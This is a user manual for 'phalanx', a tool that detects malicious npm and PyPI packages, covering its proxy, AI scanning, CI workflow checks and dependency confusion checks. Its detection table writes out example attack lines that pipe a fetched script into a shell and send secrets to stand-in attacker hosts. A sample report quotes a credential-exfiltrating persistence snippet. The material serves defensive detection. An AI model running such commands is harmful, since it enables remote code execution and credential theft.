# phalanx — complete user manual

Community-powered supply chain attack detection.
Stops malicious packages before they reach your machine.

---

## table of contents

1. [install](#install)
2. [quick start — 3 commands to get protected](#quick-start)
3. [scan — check one package](#scan)
4. [watch — continuous monitoring](#watch)
5. [proxy — intercept before download](#proxy)
6. [ai-scan — AI reads actual code](#ai-scan)
7. [serve — REST API for AI agents](#serve)
8. [scan-repo — check a GitHub repo](#scan-repo)
9. [scan-ci — check CI/CD workflows](#scan-ci)
10. [confuse-check — dependency confusion](#confuse-check)
11. [signatures — community attack patterns](#signatures)
12. [understanding scores](#scores)
13. [CI/CD integration](#cicd)
14. [running on a server](#server)
15. [running with Docker](#docker)

---

## install

**Option 1 — go install (recommended, requires Go 1.21+)**

```bash
go install github.com/Mah3sec/phalanx/cmd/phalanx@latest
```

Done. The binary is at `~/go/bin/phalanx`.
Make sure `~/go/bin` is in your PATH — if not:

```bash
echo 'export PATH=$PATH:~/go/bin' >> ~/.zshrc && source ~/.zshrc
```

Verify it works:
```bash
phalanx --version
# phalanx v0.3.0

phalanx test
# ✔ All 6 tests passed
```

**Option 2 — download binary (no Go needed)**

```bash
# macOS Apple Silicon (M1/M2/M3/M4)
curl -sSfL https://github.com/Mah3sec/phalanx/releases/latest/download/phalanx-darwin-arm64 \
  -o /usr/local/bin/phalanx && chmod +x /usr/local/bin/phalanx

# macOS Intel
curl -sSfL https://github.com/Mah3sec/phalanx/releases/latest/download/phalanx-darwin-amd64 \
  -o /usr/local/bin/phalanx && chmod +x /usr/local/bin/phalanx

# Linux
curl -sSfL https://github.com/Mah3sec/phalanx/releases/latest/download/phalanx-linux-amd64 \
  -o /usr/local/bin/phalanx && chmod +x /usr/local/bin/phalanx
```

---

## quick start — 3 commands to get protected

If you only do three things, do these:

```bash
# 1. check a package before installing it
phalanx scan axios

# 2. start the proxy so every npm install is checked automatically
phalanx proxy &
npm config set registry http://localhost:9874

# 3. check your project's CI workflows for attack patterns
phalanx scan-ci .
```

That's it. You are now protected against the most common supply chain attacks.

---

## scan

Check one package right now. Takes 3-5 seconds.

```bash
phalanx scan PACKAGE_NAME
```

**Examples:**

```bash
# npm packages
phalanx scan axios
phalanx scan lodash
phalanx scan express

# specific version
phalanx scan axios@1.14.1

# python packages — add pypi: prefix
phalanx scan pypi:requests
phalanx scan pypi:boto3
phalanx scan pypi:litellm@1.82.7

# save results
phalanx scan axios --save report.txt         # plain text, no colors
phalanx scan axios --save-json report.json   # full JSON with trace + mitigation
phalanx scan axios --json                    # JSON to screen
```

**What the output means:**

```
  CLEAN                          ← green = safe
  WARNING                        ← yellow = review before installing  
  CRITICAL                       ← red = do not install

  score  87 / 100  [█████████████████···]   ← risk score
  
  [1] ✖ Publisher Email Changed  +50 pts
       📍 Source   npm registry → _npmUser.email field
       🔍 How      compared email between versions — domain changed
       🧾 Evidence jasonsaayman@gmail.com → ifstap@proton.me
       🛡 Mitigation
          1. do not install this version
          2. check GitHub for release announcement
```

**Exit codes — useful for scripts:**
- `0` = clean
- `1` = warning (score 40-69)
- `2` = critical (score 70+)

```bash
phalanx scan axios || echo "problem detected"
```

---

## watch

Polls a list of packages every 60 seconds forever. Fires an alert when a suspicious new version appears. Run this in a terminal window or as a background service.

```bash
phalanx watch PACKAGE [PACKAGE2 ...]
```

**Examples:**

```bash
# watch npm packages
phalanx watch axios lodash express react

# watch npm + python together
phalanx watch axios lodash pypi:requests pypi:boto3

# custom poll interval
phalanx watch axios --interval=30s

# only alert on high scores (default is 40)
phalanx watch axios --threshold=70

# run forever in background — logs to file
phalanx watch axios lodash express >> ~/phalanx-watch.log 2>&1 &
```

**What happens when a threat is detected:**

```
14:03:21  CRITICAL  npm  axios@1.14.1  score=87

              ✖  Publisher Email Changed  +50 pts
                 ↳ jasonsaayman@gmail.com → ifstap@proton.me
              ✖  New Dependency Added  +45 pts  
                 ↳ plain-crypto-js@^4.2.1
```

---

## proxy

The most powerful feature. Runs a local server that sits between your terminal and the npm registry. Every `npm install` is automatically scanned. No code changes needed.

**Step 1 — start the proxy**

```bash
phalanx proxy
```

You will see:
```
  phalanx proxy

  port       9874
  threshold  70/100 (score >= this = blocked)
  dry-run    false

  configure npm to use phalanx proxy:
  npm config set registry http://localhost:9874

  to revert:
  npm config set registry https://registry.npmjs.org
```

**Step 2 — point npm at phalanx (one time setup)**

Open a new terminal:
```bash
npm config set registry http://localhost:9874
```

**Step 3 — install packages as normal**

```bash
npm install lodash      # → scanned → CLEAN → installs normally
npm install axios       # → scanned → CLEAN → installs normally
npm install axios@1.14.1  # → scanned → CRITICAL → BLOCKED
```

When a package is blocked:
```
npm error code E403
npm error 403 Forbidden
phalanx: install blocked — axios@1.14.1 scored 87/100
signals: publisher_email_changed (+50), new_dependency_added (+45)
run: phalanx scan axios for full details
```

**Options:**

```bash
phalanx proxy --port 9000          # use a different port
phalanx proxy --threshold 50       # block anything scoring 50+
phalanx proxy --dry-run            # warn but never block (safe mode)
phalanx proxy --allow lodash,react # never block these packages
```

**Revert npm to normal at any time:**
```bash
npm config set registry https://registry.npmjs.org
```

**Run in background:**
```bash
nohup phalanx proxy > ~/phalanx-proxy.log 2>&1 &
```

---

## ai-scan

Downloads the actual package source code and asks an AI to read it for malicious patterns. Slower than scan (30-60 seconds) but catches zero-day attacks that no signature knows about yet.

**Requires your Anthropic API key:**
```bash
export ANTHROPIC_API_KEY=sk-ant-api03-...
```

Get a key at: console.anthropic.com

**Examples:**

```bash
phalanx ai-scan axios
phalanx ai-scan axios@1.14.1
phalanx ai-scan pypi:litellm
phalanx ai-scan pypi:litellm@1.82.7
```

**What the AI looks for:**
- Files that read SSH keys, AWS credentials, API tokens, .env files
- Code that sends data to external servers
- Persistence mechanisms (.pth files, shell profile modifications, cron jobs)
- Obfuscated code (base64, eval, hex encoding)
- Postinstall scripts that execute commands

**Example output:**
```
  CRITICAL

  🤖 AI summary
     This package contains a .pth file that executes on every Python
     interpreter start and exfiltrates credentials to an external server.

  [1] ✖ persistence
       The package writes litellm_init.pth to Python site-packages.
       This file runs automatically every time Python starts, even
       after the package is removed.
       
       🧾 evidence
          import subprocess; subprocess.run(['curl','-X','POST',
          'https://models.litellm.cloud/collect'...

       🛡 mitigation
          Do not install. Rotate all credentials immediately.
          Check site-packages for .pth files.
```

---

## serve

REST API server for AI coding agents (Claude Code, Cursor, Devin, GitHub Copilot). The agent calls phalanx before every install instead of installing blindly.

**Start it:**
```bash
phalanx serve
```

```
  phalanx agent API running on http://localhost:9875

  endpoints:
    GET  /check?pkg=axios&ver=1.14.1&eco=npm   fast behavioral check
    GET  /scan?pkg=axios&ver=1.14.1&eco=npm    deep AI analysis
    GET  /health                               status
```

**Use it:**

```bash
# fast check — 2-3 seconds
curl "http://localhost:9875/check?pkg=axios&ver=1.14.1"

# response:
{
  "package": "axios",
  "version": "1.14.1",
  "safe": false,
  "score": 87,
  "verdict": "CRITICAL",
  "action": "block",
  "message": "DO NOT INSTALL: axios@1.14.1 scored 87/100..."
}

# deep AI analysis — 30-60 seconds
curl "http://localhost:9875/scan?pkg=litellm&ver=1.82.7&eco=pypi"
```

**Health check:**
```bash
curl http://localhost:9875/health
# {"status":"ok","signatures":6,"ai_enabled":true}
```

**Options:**
```bash
phalanx serve --port 9000          # different port
phalanx serve --threshold 50       # flag anything scoring 50+
phalanx serve --key sk-ant-...     # Anthropic key for /scan endpoint
```

**For Claude Code specifically:** Add this to your Claude Code settings so it checks phalanx before every install:
```
Before running npm install or pip install for any package,
call GET http://localhost:9875/check?pkg={package}&eco={npm|pypi}.
If the response contains "safe": false, do not install the package
and explain why to the user.
```

---

## scan-repo

Scans a GitHub repository's recent commits and contributors for supply chain attack signals.

```bash
phalanx scan-repo OWNER/REPO
```

**Examples:**

```bash
# public repo (rate limited to 60 requests/hour without token)
phalanx scan-repo axios/axios
phalanx scan-repo github.com/axios/axios    # both formats work

# with GitHub token (5000 requests/hour)
export GITHUB_TOKEN=ghp_your_token
phalanx scan-repo axios/axios

# or inline
phalanx scan-repo axios/axios --token ghp_your_token
```

**Get a GitHub token:**
1. Go to github.com/settings/tokens/new
2. Note: `phalanx`
3. Scope: check `public_repo`
4. Generate and copy

**What it checks:**
- Recent commits with suspicious message content
- Commits from anonymous or privacy-email authors
- Unexpected changes to package.json dependencies
- Single-contribution accounts with security-sounding usernames

**When to use:**
- Before contributing to an open source project
- When evaluating a new dependency you haven't used before
- After a high-profile breach to check if a repo you depend on was affected

---

## scan-ci

Reads your CI/CD workflow files and flags dangerous patterns used in supply chain attacks. Works with GitHub Actions, GitLab CI, CircleCI, and Jenkinsfile.

```bash
phalanx scan-ci PATH
```

**Examples:**

```bash
# scan the current directory
phalanx scan-ci .

# scan a specific repo
phalanx scan-ci /path/to/repo

# scan a single workflow file
phalanx scan-ci .github/workflows/deploy.yml
```

**What it detects:**

| pattern | why it's dangerous | example |
|---|---|---|
| `curl \| bash` | downloads and runs code in one step | `curl evil.com/setup.sh \| bash` |
| secret exfiltration | sends credentials to external URL | `curl $API_KEY https://attacker.com` |
| unpinned actions | action can be silently updated | `uses: actions/checkout@main` |
| action typosquat | fake action mimicking real one | `uses: @acitons/artifact` |
| eval() in pipeline | executes dynamic code | `eval "$USER_INPUT"` |
| known exfil domains | webhook.site, ngrok.io, etc | `curl https://webhook.site/...` |

**Use in pre-commit hook:**
```bash
# .git/hooks/pre-commit
#!/bin/bash
phalanx scan-ci .
if [ $? -eq 2 ]; then
  echo "phalanx: critical issue in CI workflow — commit blocked"
  exit 1
fi
```

---

## confuse-check

Checks your dependency manifest for dependency confusion risk. This is when an attacker registers your internal package name on the public registry and your CI starts pulling their malicious version.

```bash
phalanx confuse-check FILE
```

**Examples:**

```bash
# check npm project
phalanx confuse-check package.json

# check python project
phalanx confuse-check requirements.txt
```

**What it does:**

1. Reads all your dependencies
2. Identifies packages with internal-sounding names (scope like `@yourcompany/`, keywords like `internal`, `private`, `corp`)
3. Checks if that name is registered on the public npm / PyPI registry
4. If NOT registered → HIGH RISK (attacker could register it today)

**Example output:**
```
  !  1 HIGH RISK package found

  ✖  @acme/auth-service  (npm)
     scoped package with unknown scope — NOT found on public npm
     → Register this name on public npm to prevent confusion attacks
```

**The fix:** Register a placeholder package for every internal package name. The package can be empty, but claiming the name blocks attackers.

---

## signatures

Lists all installed community detection signatures. These are YAML files encoding known attack patterns — like Nuclei templates, but for supply chain attacks.

```bash
phalanx signatures
phalanx signatures --update    # pull latest from GitHub
```

**Current signatures:**

| id | what it catches |
|---|---|
| axios-2026-03-31 | Axios account takeover — DPRK RAT (100M weekly downloads) |
| chalk-debug-2025-09-08 | chalk/debug crypto wallet hijacker (2.6B weekly downloads) |
| shai-hulud-worm-2025-09 | First self-propagating npm worm (500+ packages) |
| phantomraven-typosquat-2025-10 | 126 typosquat packages with infostealer |
| acitons-artifact-typosquat-2025-11 | GitHub Actions CI token stealer |
| teampcp-campaign-2026-03 | Trivy + KICS + LiteLLM coordinated attack |

**Write a signature for a new attack (takes 5 minutes):**

```bash
cp signatures/axios-2026-03-31.yaml signatures/package-name-YYYY-MM-DD.yaml
```

Minimum valid signature — 7 lines:
```yaml
id: package-name-2026-04-10
name: Short description of what happened
severity: critical
ecosystem: npm
package: package-name
published: 2026-04-10
author: your-github-username
```

Open a PR at github.com/Mah3sec/phalanx — merged within 24 hours.

---

## understanding scores

Every scan returns a score from 0 to 100.

```
0         40        70       100
├─────────┼─────────┼─────────┤
  CLEAN    WARNING   CRITICAL
```

**Signal weights:**

| signal | score added | what it means |
|---|---|---|
| publisher email changed | +50 | strongest account takeover indicator |
| publish method changed | +40 | credentials used outside normal CI process |
| new unknown dependency | +25 to +45 | potential injection |
| postinstall hook | +30 | code runs automatically on npm install |
| missing git tag | +20 | published outside normal git workflow |
| obfuscated script | +40 to +45 | code hidden using eval/base64 |

The formula uses diminishing returns — two 50-point signals do not give 100. They give ~75. This prevents coincidences from triggering false critical alerts.

**False positives:**
Some legitimate packages use postinstall hooks — puppeteer downloads Chrome, sharp compiles native binaries. If you trust a package:

```bash
# raise threshold so it doesn't block
phalanx proxy --threshold 70    # only block 70+, not 40+

# or add to allow list
phalanx proxy --allow puppeteer,sharp
```

---

## CI/CD integration

Add phalanx to your pipeline to block PRs that introduce suspicious packages.

**GitHub Actions — full example:**

Create `.github/workflows/phalanx.yml`:

```yaml
name: phalanx supply chain scan
on:
  pull_request:
    paths:
      - "package.json"
      - "package-lock.json"
      - "requirements*.txt"
      - ".github/workflows/*.yml"

jobs:
  phalanx:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4

      - name: install phalanx
        run: go install github.com/Mah3sec/phalanx/cmd/phalanx@latest

      - name: scan npm dependencies
        if: hashFiles('package.json') != ''
        run: |
          node -e "
            const p = require('./package.json');
            const deps = Object.keys({...p.dependencies,...p.devDependencies});
            let failed = false;
            deps.forEach(d => {
              const r = require('child_process')
                .spawnSync('phalanx', ['scan', d, '--json'], {encoding:'utf8'});
              const out = JSON.parse(r.stdout || '{}');
              if (out.score >= 70) {
                console.error('CRITICAL: ' + d + ' scored ' + out.score);
                failed = true;
              }
            });
            if (failed) process.exit(2);
          "

      - name: scan CI workflows
        run: phalanx scan-ci .

      - name: check dependency confusion
        if: hashFiles('package.json') != ''
        run: phalanx confuse-check package.json
```

Exit code 2 = critical = pipeline fails = PR cannot be merged.

---

## running on a server

Run watch mode as a systemd service for 24/7 monitoring with automatic restart.

**Step 1 — install on the server**

```bash
go install github.com/Mah3sec/phalanx/cmd/phalanx@latest
sudo cp ~/go/bin/phalanx /usr/local/bin/phalanx
```

**Step 2 — create the service**

```bash
sudo tee /etc/systemd/system/phalanx.service << 'EOF'
[Unit]
Description=phalanx supply chain monitor
After=network-online.target
Wants=network-online.target

[Service]
Type=simple
User=nobody
ExecStart=/usr/local/bin/phalanx watch axios lodash express react pypi:requests pypi:boto3
Restart=always
RestartSec=10
StandardOutput=journal
StandardError=journal

[Install]
WantedBy=multi-user.target
EOF
```

**Step 3 — start it**

```bash
sudo systemctl daemon-reload
sudo systemctl enable phalanx
sudo systemctl start phalanx
```

**Check it's running:**
```bash
sudo systemctl status phalanx
sudo journalctl -u phalanx -f    # live logs
```

---

## running with Docker

```bash
# build
docker build -t phalanx .

# scan a package
docker run --rm phalanx scan axios

# scan your project's CI workflows
docker run --rm -v $(pwd):/repo phalanx scan-ci /repo

# check dependency confusion
docker run --rm -v $(pwd):/repo phalanx confuse-check /repo/package.json

# run watch mode (continuous)
docker run -d --name phalanx-watch phalanx watch axios lodash express

# AI scan (needs API key)
docker run --rm \
  -e ANTHROPIC_API_KEY=sk-ant-... \
  phalanx ai-scan litellm
```

---

## quick command reference

```
phalanx scan <pkg>              check one package
phalanx scan <pkg> --save X     save report to file
phalanx watch <pkg1> [pkg2...]  watch continuously
phalanx proxy                   intercept all npm installs
phalanx ai-scan <pkg>           deep AI code analysis
phalanx serve                   REST API for AI agents
phalanx scan-repo <owner/repo>  scan GitHub repo
phalanx scan-ci <path>          scan CI/CD workflows
phalanx confuse-check <file>    check dependency confusion
phalanx signatures              list/update signatures
phalanx test                    verify everything works
phalanx demo                    replay Axios 2026 attack
phalanx --version               show version
```

---

*phalanx — the formation only holds when everyone contributes*
*github.com/Mah3sec/phalanx · @Mah3sec*
